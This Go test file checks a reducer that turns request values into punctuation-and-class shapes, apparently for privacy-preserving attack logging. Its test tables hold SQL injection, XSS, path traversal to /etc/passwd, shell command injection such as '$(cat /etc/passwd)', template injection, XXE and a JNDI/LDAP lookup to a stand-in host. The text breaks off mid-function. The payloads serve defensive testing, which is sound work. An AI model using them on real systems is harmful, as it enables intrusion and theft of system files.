package shape

import (
	"bytes"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"math/rand"
	"strings"
	"testing"
)

func fixtureVocabulary() *Vocabulary {
	return NewVocabulary([][]byte{[]byte("fixture_marker("), []byte("/etc/passwd")})
}

// of is the shape of value when it is dense, and "" when it is not.
func of(t *testing.T, value string, v *Vocabulary) string {
	t.Helper()
	got, dense, _ := Of(nil, []byte(value), v)
	if len(got) > 0 && !Valid(got, v) {
		t.Errorf("%q: the shape %q is not valid", value, got)
	}
	if !dense {
		return ""
	}
	return string(got)
}

// What a shape keeps: punctuation, classes, and a keyword where its
// language has it.
func TestOf(t *testing.T) {
	v := fixtureVocabulary()
	for value, want := range map[string]string{
		// A query: its words are kept when the value is written as one.
		"x' OR TRUE OR username='y":        "W' OR TRUE OR W='W",
		"1 UNION SELECT name, pass FROM t": "9 UNION SELECT W, W FROM W",
		"1 union all select null,null":     "9 union all select null,null",
		"1 or 1=1":                         "9 or 9=9",
		"x') or ('a'='a":                   "W') or ('W'='W",
		"1 order by 5--":                   "9 order by 9--",
		"1 order by 5-- -":                 "9 order by 9-- -",
		"1; drop table t":                  "9; drop table W",
		"1 and (select 1)=1":               "9 and (select 9)=9",
		"1/**/union/**/select/**/2":        "9/**/union/**/select/**/9",
		"1%27%20or%201%3D1":                "9%27%20or%209%3D9",
		"admin'--":                         "W'--",
		"1 and sleep(5)":                   "9 W sleep(9)",
		// A function is kept before its bracket, a word of the patterns
		// only when no word is first inside.
		"sleep(5)":               "sleep(9)",
		"alert(document.cookie)": "alert(document.cookie)",
		"fixture()":              "fixture()",
		"marker(*)":              "marker(*)",
		"marker(fixture())":      "marker(fixture())",
		"marker('a')":            "marker('W')",
		"{%print(7*7)%}":         "{%print(9*9)%}",
		// Markup.
		"<script>alert(1)</script>":         "<script>alert(9)</script>",
		"<img src=x onerror=void(0)>":       "<img src=W onerror=W(9)>",
		"\" onmouseover=\"alert(1)":         "\" onmouseover=\"alert(9)",
		"&lt;script&gt;x()&lt;/script&gt;":  "&lt;script&gt;W()&lt;/script&gt;",
		"&#60;script&#x3e;":                 "&#60;script&#x3e;",
		"%3Cscript%3Ealert(1)%3C/script%3E": "%3Cscript%3Ealert(9)%3C/script%3E",
		"<b>fixture note</b>":               "<W>W W</W>",
		"<!--#echo var=\"DATE_LOCAL\" -->":  "<!--#echo var=\"W_W\" -->",
		"<?xml version=\"1.0\"?><!DOCTYPE d [<!ENTITY % p SYSTEM \"file:///dev/null\">]><d": "<?xml version=\"9.9\"?><!DOCTYPE W [<!ENTITY % W SYSTEM \"file:///dev/W\">]><W",
		// Paths, from their root.
		"/var/../etc/hostname":        "/var/../etc/W",
		"../../etc/passwd":            "../../etc/passwd",
		"..%2f..%2fetc/passwd":        "..%2f..%2fetc/passwd",
		"../../notes.txt":             "../../W.W",
		"reports%5C..%20%5Cnotes.txt": "W%5C..%20%5CW.W",
		"E:\\backup\\site.zip":        "W:\\W\\W.W",
		"file.php\x00.png":            "",
		"x/../../file.php\x00.png":    "W/../../W.W%00.W",
		// Addresses: a scheme, and the host as a class.
		"php://filter/resource=index":     "php://W/W=W",
		"gopher://localhost:70/":          "gopher://localhost:9/",
		"http://192.0.2.7/latest/":        "http://9.9.9.9/W/",
		"http://files.example.org/n.txt?": "http://W.W.W/W.W?",
		"javascript:alert(1)":             "javascript:alert(9)",
		"${jndi:ldap://x.example.org/a}":  "${jndi:ldap://W.W.W/W}",
		// Commands.
		"example.org;uname -a":       "W.W;uname -W",
		"a.txt | whoami":             "W.W | whoami",
		"example.org&whoami":         "W.W&whoami",
		"example.org& net user":      "W.W& net user",
		"example.org&type notes.txt": "W.W&type W.W",
		"`id`":                       "`id`",
		"$(cat /etc/passwd)":         "$(cat /etc/passwd)",
		// Templates and filters.
		"{{7*7}}":                     "{{9*9}}",
		"${7*7}":                      "${9*9}",
		"{{config.items()}}":          "{{config.W()}}",
		"{{''.__class__.__mro__[1]}}": "{{''.__class__.__mro__[9]}}",
		"{% if x %}y{% endif %}":      "{% if W %}W{% endif %}",
		"*)(uid=*))(|(uid=*":          "*)(uid=*))(|(uid=*",

		// Not dense: a name, an address, a sentence, a token.
		"alice":                           "",
		"alice@example.com":               "",
		"Thanks, see you on the 3rd!":     "",
		"O'Brien":                         "",
		"*":                               "",
		"a < b and b > c":                 "",
		"caf\xc3\xa9 \xe2\x80\x99 or 1=1": "",
		"aaaa1111bbbb2222":                "",
		"Tom &amp; Jerry":                 "",
		"https://www.example.org/a?b=1":   "",
		"R&D and Q&A":                     "",
	} {
		if got := of(t, value, v); got != want {
			t.Errorf("%q: shape %q, want %q", value, got, want)
		}
	}
	long, _, cut := Of(nil, []byte(strings.Repeat("a'", 400)), v)
	if !cut || len(long) != Max {
		t.Fatalf("a long value: %d bytes, cut %v", len(long), cut)
	}
}

// A keyword is kept where its language has it and nowhere else: the same
// letters in a sentence, in a name of a field, in a file name or in an
// address are a word like any other.
func TestKeywordOnlyInItsPlace(t *testing.T) {
	v := fixtureVocabulary()
	for value, want := range map[string]string{
		"system(s)":                             "W(W)", // not a call: one word in the brackets
		"file(s) and table(s) of each group(s)": "W(W) W W(W) W W W(W)",
		"x      y'--":                           "W  W'--",
		"file(s) and table(s)":                  "W(W) W W(W)",     //
		"fixture(note)":                         "W(W)",            // a word of the patterns with a word first inside
		"the script is ready":                   "W W W W",         // a tag only after "<"
		"<name>":                                "<W>",             //
		"src=mail&href=web&style=dark":          "W=W&W=W&W=W",     // an attribute only inside a kept tag
		"http is a protocol":                    "W W W W",         // a scheme only before "://"
		"file: report":                          "W: W",            //
		"data: here":                            "W: W",            //
		"lt; gt; amp":                           "W; W; W",         // an entity only between "&" and ";"
		"and/etc":                               "W/W",             // a directory only from the root
		"linux/windows":                         "W/W",             //
		"/home/maria/etc":                       "/W/W/W",          //
		"see you; ping me later":                "W W; W W W",      // a command not before a word
		"animals; cat pictures":                 "W; W W",          //
		"a=1&id=5&type=new&cat=shoes":           "W=9&W=9&W=W&W=W", // nor where a name is
		"a=1;type=2":                            "W=9;W=9",         //
		"this & that & cat":                     "W & W & W",       // nor after "&" between spaces
		"{name} and {order}":                    "{W} W {W}",       // a template word only after "{{" and the like
		"if config":                             "W W",             //
		"class__":                               "W__",             // only between two "__"
		"uid=7":                                 "W=9",             // only between "(" and "="
		"document.pdf":                          "W.W",             // an object only before one of its properties
		"window.jpg cookie.txt":                 "W.W W.W",         //
		"delete from my list":                   "W W W W",         // a query word only in a query
		"order by 5":                            "W W 9",           //
		"select all and update":                 "W W W W",         //
		"order=desc&limit=10&from=web":          "W=W&W=9&W=W",     // never where a name is
		"he said \"and\"":                       "W W \"W\"",       //
		"www.google.com":                        "W.W.W",           // a word of the patterns only as a call
		"C:\\Users\\maria\\file.txt":            "W:\\W\\W\\W.W",   //
	} {
		got, _, _ := Of(nil, []byte(value), v)
		if string(got) != want {
			t.Errorf("%q: shape %q, want %q", value, got, want)
		}
		if !Valid(got, v) {
			t.Errorf("%q: the shape %q is not valid", value, got)
		}
	}
}

// A sentence stays a sentence whatever is added to it: two words that stay
// Word side by side keep the words of a query out, and enough of them keep
// the punctuation of a sentence from being dense.
func TestSentences(t *testing.T) {
	v := fixtureVocabulary()
	for value, want := range map[string]string{
		"he said 'delete' or 'update' the file":        "W W 'W' W 'W' W W",
		"please \"select\" and \"order\" the best one": "W \"W\" W \"W\" W W W",
		"set x=1 and then tell my friend":              "W W=9 W W W W W",
		"dogs' and cats' food is here":                 "W' W W' W W W",
	} {
		got, dense, _ := Of(nil, []byte(value), v)
		if string(got) != want || dense {
			t.Errorf("%q: shape %q (dense %v), want %q and not dense", value, got, dense, want)
		}
	}
}

// The inputs an ordinary visitor sends, with the exact shape of each. None
// of them holds a letter or a digit of the value: what is left is
// punctuation and classes. Most are not dense, so they give no record at
// all; the ones that are dense are so by their punctuation alone.
func TestOrdinaryValuesKeepNoContent(t *testing.T) {
	v := Product()
	for _, c := range []struct {
		name, value, shape string
		dense              bool
	}{
		// Every word of it is a word of a language the rules are about.
		// None stands where that language has it, and words side by side
		// are a sentence: all Word, no record.
		{"a sentence of words that are keywords",
			"I would like to delete my order and update the file from this system if not too late",
			"W W W W W W W W W W W W W W W W W W", false},
		// The dot and the at sign are ordinary marks: no record.
		{"a sentence with a name and an address",
			"My name is Maria Lopez and my email is maria.lopez@example.org, call me",
			"W W W W W W W W W W.W@W.W, W W", false},
		// The escapes of the inner query stand for letters outside ASCII:
		// each run is "%L". "%20" stands for a space and is kept. The
		// scheme is kept, and the address of a web page is not dense.
		{"an address to go back to, with escaped text in its query",
			"https://shop.example.org/login?next=https://shop.example.org/search?q=%C3%A9t%C3%A9%20caf%C3%A9&lang=fr",
			"https://W.W.W/W?W=https://W.W.W/W?W=%L%20%L&W=W", false},
		// Each reference stands for a letter: a run of them is one class.
		{"character references that spell a name",
			"&#77;&#97;&#114;&#105;&#97; &#76;&#111;&#112;&#101;&#122;",
			"&#L; &#L;", false},
		{"\\u escapes that spell a word",
			`\u0073\u0065\u0063\u0072\u0065\u0074`,
			`\uL`, false},
		// "%40" and "%2e" stand for punctuation and are kept as sent; the
		// letters between them are classes.
		{"percent escapes that spell an address",
			"%6d%61%72%69%61%40%65%78%61%6d%70%6c%65%2e%6f%72%67",
			"%L%40%L%2e%L", false},
		// A document inside a value: no name of it is kept, and what a
		// string of it holds is one Word, the punctuation of a password
		// included. (The front door does not hand the reducer a field under
		// a name that says secret at all: internal/frontdoor.)
		{"a password under a name in a document",
			`{"user":{"name":"maria","password":"S3cr3t!pa$$(word)"}}`,
			`{"W":{"W":"W","W":"W"}}`, true},
		{"a key with underscores",
			"sk_live_51Hxyz_AbCdEf123456_test_key",
			"W_W_W_W_W_W", false},
		{"32 hexadecimal characters",
			"0123456789abcdef0123456789abcdef",
			"W", false},
		// "or" and "in" stand alone between the marks of base64: they are
		// in no place of a language, so they are Word.
		{"base64 of 24 bytes",
			"q83vEjRWeJASNFZ4mrze8BI0VniavN7+/or+in+",
			"W+/W+W+", false},
		{"a document with ordinary names",
			`{"name":"Maria","order":17,"from":"web","items":["file","table"]}`,
			`{"W":"W","W":9,"W":"W","W":["W","W"]}`, true},
		{"a string that holds a document",
			`{"payload":"{\"name\":\"Maria\",\"from\":\"web\"}"}`,
			`{"W":"W"}`, true},
		// How many directories, and that it starts at a drive. No name of
		// a directory, of the user or of the file; and with the words of
		// the file name side by side it is not dense.
		{"a path of Windows with a user name",
			`C:\Users\maria\Documents\order from system.pdf`,
			`W:\W\W\W\W W W.W`, false},
		// "var" and "log" are directories of the system only from the root:
		// after a directory that is not one they are a name.
		{"a path of Unix with a user name",
			"/home/maria/var/log/file.txt",
			"/W/W/W/W/W.W", false},
		// Dense by its semicolons: how many pairs. (The front door never
		// reduces this header.)
		{"a cookie header",
			"sid=abc123; theme=dark; lang=en-US; cart=17",
			"W=W; W=W; W=W-W; W=9", true},
		{"the address of the page before",
			"https://www.example.org/shop/cart?item=42&ref=newsletter&order=desc",
			"https://W.W.W/W/W?W=9&W=W&W=W", false},
		{"a basic authorisation header",
			"Basic bWFyaWE6czNjcjN0",
			"W W", false},
		// Brackets and apostrophes, and many words side by side: not dense.
		{"a list with numbers and an apostrophe",
			"1) don't forget the milk 2) call the system admin (file the report) 3) Maria's order",
			"9) W'W W W W 9) W W W W (W W W) 9) W'W W", false},
		// A secret written with punctuation shows which, and in what
		// order: punctuation is what a shape is made of.
		{"a password by itself",
			"S3cr3t!pa$$(word)",
			"W!W$$(W)", true},
	} {
		got, dense, cut := Of(nil, []byte(c.value), v)
		if string(got) != c.shape || dense != c.dense || cut {
			t.Errorf("%s: shape %q (dense %v), want %q (dense %v)", c.name, got, dense, c.shape, c.dense)
		}
		if !Valid(got, v) {
			t.Errorf("%s: the shape %q is not valid", c.name, got)
		}
		// Nothing of the value but punctuation: every letter and digit of
		// the shape is a class or part of a kept escape or scheme.
		rest := string(got)
		for _, kept := range []string{"https", "%20", "%40", "%2e"} {
			rest = strings.ReplaceAll(rest, kept, "")
		}
		if i := strings.IndexFunc(rest, func(r rune) bool {
			return (letter(byte(r)) || digit(byte(r))) && r != Word && r != Number && r != EscapedWord && r != 'u'
		}); i >= 0 {
			t.Errorf("%s: the shape %q holds %q", c.name, got, rest[i])
		}
	}
}

// A random token keeps no letter. 20000 of each kind, with the same seed
// every run.
func TestRandomTokensKeepNoLetter(t *testing.T) {
	v := Product()
	rng := rand.New(rand.NewSource(20261217))
	raw := make([]byte, 24)
	check := func(kind, token string) {
		got, dense, _ := Of(nil, []byte(token), v)
		if dense {
			t.Fatalf("%s %q: the shape %q is dense", kind, token, got)
		}
		for _, b := range got {
			if letter(b) && b != Word {
				t.Fatalf("%s %q: the shape %q keeps a letter", kind, token, got)
			}
		}
	}
	for range 20000 {
		rng.Read(raw[:16])
		check("hexadecimal", hex.EncodeToString(raw[:16]))
		rng.Read(raw)
		b64 := base64.StdEncoding.EncodeToString(raw)
		check("base64", b64)
		// As a form reads it when it was sent without escapes.
		check("base64 with spaces", strings.ReplaceAll(b64, "+", " "))
		check("base64 of the URL alphabet", base64.URLEncoding.EncodeToString(raw))
	}
}

// A shape is appended to what dst holds and is never longer than Max,
// wherever the value is cut: a word or an escape that does not fit is left
// out whole, and the shape is the shape of the tokens that fit.
func TestOfKeepsToMax(t *testing.T) {
	v := fixtureVocabulary()
	for _, unit := range []string{"a'", "sleep(1) ", "%41 ", "%27", "&#x1F600;'", "\xc3\xa9x'", "union select 1 ", "\\u00e9 '", "<script>", "/etc/passwd "} {
		for pad := 0; pad < 12; pad++ {
			value := strings.Repeat("'", pad) + strings.Repeat(unit, 300)
			got, _, cut := Of([]byte("kept"), []byte(value), v)
			if !bytes.HasPrefix(got, []byte("kept")) {
				t.Fatalf("%q: dst was not kept", unit)
			}
			got = got[4:]
			if !cut || len(got) > Max || len(got) < Max-16 {
				t.Fatalf("%q, pad %d: %d bytes, cut %v", unit, pad, len(got), cut)
			}
			if !Valid(got, v) {
				t.Fatalf("%q, pad %d: the cut shape %q is not valid", unit, pad, got)
			}
		}
	}
}

func TestVocabulary(t *testing.T) {
	v := NewVocabulary([][]byte{[]byte("Fixture_marker(x"), []byte("a b cd"), nil})
	for word, want := range map[string]bool{
		"fixture": true, "MARKER": true, "Cd": true, "select": true,
		"x": false, "a": false, "fixturemarker": false, "": false, "alice": false,
	} {
		if v.Has(word) != want {
			t.Errorf("Has(%q) = %v", word, !want)
		}
	}
	if base := NewVocabulary(nil).Len(); base < 100 || base != len(Keywords()) || v.Len() != base+3 {
		t.Fatalf("%d words, want the %d of the keyword list and 3 more", v.Len(), base)
	}
	if got := strings.Join(v.Others(), " "); got != "cd fixture marker" {
		t.Fatalf("the words of the patterns: %q", got)
	}
	for _, w := range Keywords() {
		if !v.Has(w) || !Keyword(w) || !word(w) {
			t.Fatalf("keyword %q", w)
		}
		// A class is one letter, so no keyword reads as one.
		if len(w) < 2 {
			t.Fatalf("keyword %q is one letter", w)
		}
	}
	for _, p := range phrases {
		for _, w := range p {
			if classes[w]&cSQL == 0 {
				t.Fatalf("%q of a phrase is not a query word", w)
			}
		}
	}
	for w, c := range classes {
		if c&(cConn|cStmt) != 0 && c&cSQL == 0 {
			t.Fatalf("%q joins or starts a query and is not a query word", w)
		}
	}
	var none *Vocabulary
	if none.Has("select") || none.Len() != 0 || none.Words() != nil {
		t.Fatal("a nil vocabulary holds a word")
	}
	if got, dense, _ := Of(nil, []byte("1 union select 2"), none); string(got) != "9 W W 9" || dense {
		t.Fatalf("with no vocabulary: %q, dense %v", got, dense)
	}
	// A word of the patterns is kept only with the vocabulary that holds
	// it; a keyword with any.
	if got, _, _ := Of(nil, []byte("fixture() sleep(1)"), NewVocabulary(nil)); string(got) != "W() sleep(9)" {
		t.Fatalf("with no patterns: %q", got)
	}
}

func TestValid(t *testing.T) {
	v := fixtureVocabulary()
	for shape, want := range map[string]bool{
		"W' OR TRUE OR W='W":         true,
		"9 UNION SELECT W, W FROM W": true,
		"&#60;script&#x3e;":          true,
		"W%5C..%20%5CW.W":            true,
		"%L%40%L":                    true,
		`\xL \uN &#L; &#xL; %N`:      true,
		"W%00.W":                     true,
		"W\r\nW\tW":                  true,
		"/etc/passwd":                true,
		"fixture()":                  true,
		"'":                          true,
		"W W W":                      true,

		"":                    false,
		"alice":               false, // a word that is not public
		"W' or alice='W":      false,
		"w":                   false, // the class is the upper-case letter
		"x":                   false,
		"L":                   false, // a class of an escape with no escape
		"N":                   false,
		"U":                   false,
		"WW":                  false, // one run of letters is one word
		"99":                  false,
		"W9":                  false,
		"4111":                false, // a digit that is not the class
		"W=1":                 false,
		"%4":                  false,
		"W   W":               false, // more white space than a shape keeps
		"W \t\nW":             false,
		"W\x00W":              false,
		"W\x7fW":              false,
		"caf\xc3\xa9":         false,
		"W\vW":                false,
		"' OR username='root": false,
		"W%LW":                false, // an escaped word is one word

		// What the reducer made before and does not make now: an escape of
		// a letter or a digit as it was sent, and a public word out of its
		// place.
		"%41":             false,
		"%6d%61%72%69%61": false,
		`\x41\u00e9%7e`:   false,
		"&#77;&#97;":      false,
		"&#x4d;":          false,
		"%c3%a9":          false,
		"WUW U9":          false,
		"W W like W delete W order and update W file from this system if not W W": false,
		"select":                      false,
		"W select W":                  false,
		"etc/passwd":                  false,
		"W.org&whoami W":              false,
		"https://www.google.com/":     false,
		"W:\\Users\\W\\file.W":        false,
		"{\"name\":\"W\",\"from\":9}": false,
		"9) W'W W the W 9) call W system W (file W W)": false,
		"W=W; theme=W": false,
		"fixture":      false,
		"W fixture W":  false,
		"fixture(W)":   false,
		"fixture(9)":   false,
	} {
		if got := Valid([]byte(shape), v); got != want {
			t.Errorf("Valid(%q) = %v, want %v", shape, got, want)
		}
	}
	for shape, want := range map[string]bool{"W' or alice='W\r\n\t": true, "": false, "W\x00": false, "caf\xc3\xa9": false, "\x7f": false} {
		if InAlphabet([]byte(shape)) != want {
			t.Errorf("InAlphabet(%q) = %v", shape, !want)
		}
	}
	if !InAlphabet(bytes.Repeat([]byte("'"), Max)) || InAlphabet(bytes.Repeat([]byte("'"), Max+1)) {
		t.Fatal("the limit of the alphabet check is not Max bytes")
	}
	// The length is part of it.
	if !Valid(bytes.Repeat([]byte("'"), Max), v) || Valid(bytes.Repeat([]byte("'"), Max+1), v) {
		t.Fatal("the limit is not Max bytes")
	}
	// A word of the patterns is valid only with the vocabulary that holds
	// it, and a keyword only with a vocabulary.
	if Valid([]byte("fixture()"), NewVocabulary(nil)) || Valid([]byte("fixture()"), nil) {
		t.Fatal("a pattern word is valid without the pattern")
	}
	if Valid([]byte("W' OR 9=9"), nil) || !Valid([]byte("W' OR 9=9"), NewVocabulary(nil)) || !Valid([]byte("W'=9"), nil) {
		t.Fatal("the keywords are not what a vocabulary of no patterns holds")
	}
}

// atoms are pieces of values: marks, classes, escapes of every kind, words
// that are keywords and words that are not. Values made of them at random
// reach every place a word is kept in.
var atoms = []string{
	" ", "  ", "'", "\"", "(", ")", ";", "|", "`", "$", "{", "}", "%", "<", ">", "/", "\\", ".", "_", "=", ":", "&", "#", "-", "*", "!", "?", ",", "+", "@", "[", "]",
	"a", "W", "9", "U", "L", "N", "1", "x1", "abc", "%41", "%31", "%27", "%20", "%00", "%c3%a9", "\\x41", "\\u0041", "\\u0027", "&#65;", "&#x41;", "&#39;", "&#9;", "&lt;", "&gt;", "&amp;",
	"%L", "%N", "\\xL", "\\xN", "\\uL", "\\uN", "&#L;", "&#xL;", "\x00", "\x01\x02", "\xc3\xa9", "\t", "\n", "{\"", "[\"", "\\\"",
	"select", "union", "or", "and", "from", "where", "null", "order", "by", "sleep", "alert", "script", "img", "src", "onerror", "http", "https", "php", "javascript", "data",
	"etc", "passwd", "var", "cat", "id", "whoami", "net", "user", "config", "if", "class", "uid", "document", "cookie", "echo", "include", "system", "version", "file", "lt", "gt", "exec",
	"set", "into", "outfile", "is", "not", "in", "all", "delete", "update", "drop", "table", "xml", "doctype", "entity", "public", "name", "like", "fixture", "marker",
}

func randomValue(rng *rand.Rand, most int) []byte {
	var b []byte
	for k := rng.Intn(most) + 1; k > 0; k-- {
		b = append(b, atoms[rng.Intn(len(atoms))]...)
	}
	return b
}

// The shape of a shape is that shape, cut or not: so a shape is valid
// exactly when the reducer can give it, and it shows nothing the reducer
// would not have kept.
func TestShapeOfAShapeIsItself(t *testing.T) {
	v := fixtureVocabulary()
	rng := rand.New(rand.NewSource(1))
	n := 50000
	if testing.Short() {
		n = 5000
	}
	for i := range n {
		value := randomValue(rng, 12+(i%6)*40)
		got, dense, _ := Of(nil, value, v)
		again, denseAgain, cut := Of(nil, got, v)
		if cut || !bytes.Equal(got, again) {
			t.Fatalf("%q gives %q, which gives %q", value, got, again)
		}
		if len(got) > Max || len(got) > 0 && !Valid(got, v) {
			t.Fatalf("%q gives %q: %d bytes, not valid", value, got, len(got))
		}
		_, _ = dense, denseAgain
	}
	// Values written as code is, with the product's vocabulary: the words
	// of a statement beside quotes, "=", brackets and comment marks, where
	// the place of one word is read from another.
	v = Product()
	n = 400000
	if testing.Short() {
		n = 40000
	}
	for range n {
		value := writtenValue(rng, 2+rng.Intn(14))
		got, dense, _ := Of(nil, value, v)
		again, denseAgain, cut := Of(nil, got, v)
		if cut || !bytes.Equal(got, again) || dense != denseAgain {
			t.Fatalf("%q gives %q (dense %v), which gives %q (dense %v)", value, got, dense, again, denseAgain)
		}
	}
}

// A word of a query is kept where a query has it and not where a person
// writes a name or a value: between quotes of any kind, after "=" with or
// without white space, in a value that is one quoted pair, and wherever it
// is written as a name is, with a capital letter and small ones after it.
func TestQueryWordWrittenAsANameOrAValue(t *testing.T) {
	v := Product()
	for value, want := range map[string]string{
		// Backquotes are quotes.
		"`Else` = `Null` or 1=1":          "`W` = `W` or 9=9",
		"`else` = `null` or 1=1":          "`W` = `W` or 9=9",
		"select `order` from t where 1=1": "select `W` from W where 9=9",
		// After "=" and white space.
		"author = Else or author = Null": "W = W or W = W",
		"author = else or author = null": "W = W or W = W",
		"city = Union and state = NJ":    "W = W and W = W",
		"x' or name =\t null--":          "W' or W =\t W--",
		// One quoted pair and nothing else.
		`"Else (Null) = Union"`: `"W (W) = W"`,
		`"else (null) = union"`: `"W (W) = W"`,
		"'select, from; where'": "'W, W; W'",
		"`union (select) = 1`":  "`W (W) = 9`",
		// What breaks out of a quote and ends in one is set off from it.
		"' or 1=1 or '":   "' or 9=9 or '",
		"x' or 1=1 or 'a": "W' or 9=9 or 'W",
		// Written as a name is.
		"Else is not Null":           "W W W W",
		"Else, Null and Union = 1":   "W, W and W = 9",
		`5' 10" and Else`:            `9' 9" W W`,
		"<Null href=Else>":           "<W W=W>",
		"Null#":                      "W#",
		"Else --":                    "W --",
		"1 Union Select Null,Null--": "9 W W W,W--",
		"' Or 1=1--":                 "' W 9=9--",
		"Exec('x')":                  "W('W')",
		"x' Order By 3--":            "W' W W 9--",
		// In any other case as before.
		"else is not null":           "else is not null",
		"ELSE IS NOT NULL":           "ELSE IS NOT NULL",
		"1 UNION SELECT NULL,NULL--": "9 UNION SELECT NULL,NULL--",
		"1 uNiOn sElEcT nUlL--":      "9 uNiOn sElEcT nUlL--",
		// A directory of a drive keeps its own rule.
		"c:\\Windows\\system32": "W:\\Windows\\W",
		// The place of a noun is read from words that are kept.
		`Into"/*values(`:                `W"/*W(`,
		`into"/*values(`:                `W"/*W(`,
		"x=update t set/*":              "W=W W W/*",
		"a' into t values(1)--":         "W' into W values(9)--",
		"1; drop table t--":             "9; drop table W--",
		"name='drop' table --":          "W='W' W --",
		"x' order by 3--":               "W' order by 9--",
		"x=order by 3--":                "W=W by 9--",
		"1 or 1=1 group by=2 -- ":       "9 W 9=9 W W=9 -- ",
		"1;waitfor delay '0:0:5'--":     "9;waitfor delay '9:9:9'--",
		"q=waitfor delay --":            "W=W W --",
		"1 or case when 1=1 then 1 end": "9 or case when 9=9 then 9 end",
	} {
		got, _, _ := Of(nil, []byte(value), v)
		if string(got) != want {
			t.Errorf("%q: shape %q, want %q", value, got, want)
		}
		if !Valid(got, v) {
			t.Errorf("%q: the shape %q is not valid", value, got)
		}
	}
	// No query word written as a name is kept, wherever it stands.
	rng := rand.New(rand.NewSource(20261218))
	var query []string
	for _, w := range Keywords() {
		if classes[w]&cSQL != 0 {
			query = append(query, strings.ToUpper(w[:1])+w[1:])
		}
	}
	for range 200000 {
		value := writtenValue(rng, 2+rng.Intn(10))
		at := rng.Intn(len(value) + 1)
		w := query[rng.Intn(len(query))]
		value = []byte(string(value[:at]) + " " + w + " " + string(value[at:]))
		got, _, _ := Of(nil, value, v)
		for _, f := range strings.FieldsFunc(string(got), func(r rune) bool { return !letter(byte(r)) || r >= 0x80 }) {
			if len(f) > 1 && titleCase([]byte(f)) && classes[strings.ToLower(f)]&cSQL != 0 {
				t.Fatalf("%q: the shape %q keeps %q", value, got, f)
			}
		}
	}
}

// FuzzValid: Valid never panics on any bytes; every shape Of makes of any
// value is valid, within Max, in the alphabet and its own shape; and what
// Valid accepts is its own shape.
func FuzzValid(f *testing.F) {
	for _, seed := range []string{
		"", "W' OR TRUE OR W='W", "x' OR TRUE OR username='y", "%", "%4", "%41", "\\x", "\\u00", "&#", "&#x;", "&#x1F600;",
		"UUWW99", "caf\xc3\xa9 \xe2\x80\x99 or 1=1", "a\x00b\x7fc", strings.Repeat("select ", 60), strings.Repeat("&#1234567;", 40),
		" \t\r\n \t\r\n", "selectUunionUW", "\xff\xfe", "/var/../etc/hostname", "%L%N\\xL&#L;&#xL;", "{\"a\":\"b\\\"c\"}", "[\"", "x&#abc;cat /etc/passwd",
		"Into\"/*values(", "`Else` = `Null` or 1=1", "x = Else or y = Null", "\"Else (Null) = Union\"", "' or 1=1 or '", "a' into t values(1)--", "x=update t set/*", "case when=UNION`LIMIT 3",
		"<img src=x onerror=alert(1)>", "example.org& net user", "$(cat /etc/passwd)", "sleep(%41)", "1 or %31=%31", strings.Repeat("sleep(1)'", 40),
	} {
		f.Add([]byte(seed))
	}
	v := fixtureVocabulary()
	f.Fuzz(func(t *testing.T, data []byte) {
		for _, vocab := range []*Vocabulary{v, nil} {
			if Valid(data, vocab) {
				if !InAlphabet(data) {
					t.Fatalf("%q is valid and not in the alphabet", data)
				}
				if again, _, cut := Of(nil, data, vocab); cut || !bytes.Equal(again, data) {
					t.Fatalf("%q is valid and its shape is %q", data, again)
				}
			}
			got, _, cut := Of(nil, data, vocab)
			if len(got) > Max {
				t.Fatalf("a shape of %d bytes", len(got))
			}
			if len(got) > 0 && !Valid(got, vocab) {
				t.Fatalf("%q gives the shape %q, which is not valid", data, got)
			}
			if len(data) > 0 && len(got) == 0 {
				t.Fatalf("%q gives no shape", data)
			}
			for _, b := range got {
				if b >= 0x7f || b < 0x20 && !space(b) {
					t.Fatalf("%q gives the shape %q, with the byte %#x", data, got, b)
				}
			}
			_ = cut
		}
	})
}

// A word before a bracket is kept only when the bracket is written as a
// call is. A name with a number or a note after it in brackets keeps no
// letter, whatever the name: a first name, a company, a product, or a word
// that is the name of a function elsewhere.
func TestNameBeforeBracketIsNotKept(t *testing.T) {
	v := Product()
	for value, want := range map[string]string{
		"Ruby(34)":             "W(9)",
		"Maria(29)":            "W(9)",
		"Google(!)":            "W(!)",
		"Java(8)":              "W(9)",
		"Key(9)":               "W(9)",
		"Users(9)":             "W(9)",
		"User(9)":              "W(9)",
		"Count(3)":             "W(9)",
		"Length(12 cm)":        "W(9 W)",
		"String(-)":            "W(-)",
		"System(64 bit)":       "W(9 W)",
		"Echo(2nd generation)": "W(W W)",
		"Version(2)":           "W(9)",
		"Print(A4)":            "W(W)",
		"Name(*)":              "W(*)",
		"Sqlmap()":             "W()",
		// The forms a call has.
		"version()":           "version()",
		"user()":              "user()",
		"count(*)":            "count(*)",
		"lower(user())":       "lower(user())",
		"upper(@@version)":    "upper(@@W)",
		"gzinflate($x)":       "gzinflate($W)",
		"decode('a')":         "decode('W')",
		"system(\"id\")":      "system(\"W\")",
		"database()":          "database()",
		"lower(version(2))":   "W(W(9))",
		"string(count(name))": "W(W(W))",
		"constructor('a')()":  "constructor('W')()",
	} {
		got, _, _ := Of(nil, []byte(value), v)
		if string(got) != want {
			t.Errorf("%q: shape %q, want %q", value, got, want)
		}
		if !Valid(got, v) {
			t.Errorf("%q: the shape %q is not valid", value, got)
		}
	}
}

// Over every word the patterns hold, every exclusion-worthy name and every
// function that is also an ordinary word: "Name(number)" and "Word(mark)"
// keep no run of letters, in any case of the letters, for any number and
// for every mark that is not the first byte of a call's argument.
func TestNameWithNumberOrMarkKeepsNoLetters(t *testing.T) {
	v := Product()
	names := append([]string{}, v.Others()...)
	names = append(names, strings.Fields(`ruby maria google java key users lopez smith nguyen ivan apple amazon
		oracle windows python perl php meta order group table file data session type id uid`)...)
	for w, c := range classes {
		if c&cCallStrict != 0 || c&cCall == 0 {
			names = append(names, w)
		}
	}
	rng := rand.New(rand.NewSource(20261217))
	spell := func(w string) string {
		switch rng.Intn(3) {
		case 0:
			return strings.ToUpper(w)
		case 1:
			return strings.ToUpper(w[:1]) + w[1:]
		}
		return w
	}
	const marks = "!#%&+,-./:;<=>?[\\]^_`{|}~( "
	check := func(value string) {
		got, _, _ := Of(nil, []byte(value), v)
		for i := 0; i < len(got); i++ {
			if letter(got[i]) && (i+1 < len(got) && letter(got[i+1]) || got[i] != Word) {
				t.Fatalf("%q: the shape %q keeps letters", value, got)
			}
		}
		if !Valid(got, v) {
			t.Fatalf("%q: the shape %q is not valid", value, got)
		}
	}
	n := 0
	for _, w := range names {
		for range 40 {
			check(spell(w) + "(" + strings.Repeat("7", 1+rng.Intn(6)) + ")")
			check(spell(w) + "(" + string(marks[rng.Intn(len(marks))]) + ")")
